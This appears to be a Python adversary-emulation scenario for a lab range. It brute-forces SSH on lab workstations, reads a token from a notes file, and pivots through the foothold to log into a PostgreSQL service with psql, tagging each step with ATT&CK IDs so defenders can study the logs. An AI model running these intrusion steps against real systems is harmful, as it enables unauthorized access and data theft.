"""Real-terrain scenario R3 — full intrusion on real services.

Kill chain: initial_access -> credential_access -> lateral_movement -> objective.

Guess a workstation password over real ssh, read the looted token from the real home
directory, then pivot to the real PostgreSQL with a real `psql` run *from the foothold*
— so the treasure logs the connection as coming from the workstation, and the defender
reads it on the treasure's own log. No step is simulated.
"""

from realkit import jitter, parse_args, record, ssh

from bruteforce import guess

LOOT = "T1552.001"  # Unsecured Credentials: Credentials In Files
BOUNCE = "T1090.001"  # Proxy: Internal Proxy (relay through the foothold)
COLLECT = "T1213"  # Data from Information Repositories

TREASURE = "db"  # the compose service name; resolves on the vault network from the foothold


def _psql_from(host, user, password, token, db=TREASURE):
    """Run psql against the treasure from the foothold. Return True on a real login."""
    command = (
        f"PGPASSWORD={token} psql -h {db} -U vault -d vault "
        f"-w -c 'select 1' >/dev/null 2>&1 && echo PIVOT_OK"
    )
    ok, out = ssh(host, user, password, command)
    return ok and "PIVOT_OK" in out


def loot_and_bounce(rng, host, user, password, pause=(0.2, 0.6)):
    """Read the token on the foothold, then relay to the treasure. True on success."""
    ok, notes = ssh(host, user, password, "cat notes.txt")
    token = notes.split("token:")[-1].strip() if ok and "token:" in notes else None
    record("credential_access", token is not None, LOOT, action="loot", target=host)
    if token is None:
        return False
    jitter(rng, *pause)

    # A wrong token first (a real authentication failure on the treasure), then the real one.
    record("lateral_movement", False, BOUNCE, action="relay_attempt", via=host, target="db")
    _psql_from(host, user, password, "wrong-" + token)
    got = _psql_from(host, user, password, token)
    record("lateral_movement", got, BOUNCE, action="relay_result", via=host, target="db")
    record("objective", got, COLLECT, action="exfiltrate", target="db")
    return got


def intrude(rng):
    foothold = guess(rng, hosts=("ws2", "ws1"))
    if foothold is None:
        return False
    host, user, password = foothold
    return loot_and_bounce(rng, host, user, password)


if __name__ == "__main__":
    intrude(parse_args()[1])
